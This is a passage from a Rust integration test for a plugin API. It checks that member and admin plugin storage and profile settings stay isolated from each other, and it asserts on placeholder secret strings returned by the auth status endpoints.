    assert_eq!(ok_val["items"][0]["title"], "LegitCat");

    // Both Member and Admin storage/settings remain untouched and isolated
    let (st_m_prof, b_m_prof) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{mem_sid}/auth"),
        &h.member_token,
        Some(serde_json::json!({ "action": "status" })),
    )
    .await;
    assert_eq!(st_m_prof, StatusCode::OK);
    let m_prof: serde_json::Value = serde_json::from_slice(&b_m_prof).unwrap();
    assert_eq!(m_prof["profile"]["vip_label"], "MEMBER_SECRET_VAR");
    assert_eq!(m_prof["profile"]["message"], "member_secret_token");

    let (st_a_prof, b_a_prof) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{sid}/auth"),
        &h.admin_token,
        Some(serde_json::json!({ "action": "status" })),
    )
    .await;
    assert_eq!(st_a_prof, StatusCode::OK);
    let a_prof: serde_json::Value = serde_json::from_slice(&b_a_prof).unwrap();
    assert_eq!(a_prof["profile"]["vip_label"], "ADMIN_SECRET_VAR");
    assert_eq!(a_prof["profile"]["message"], "super_secret_token");

    server.abort();
}
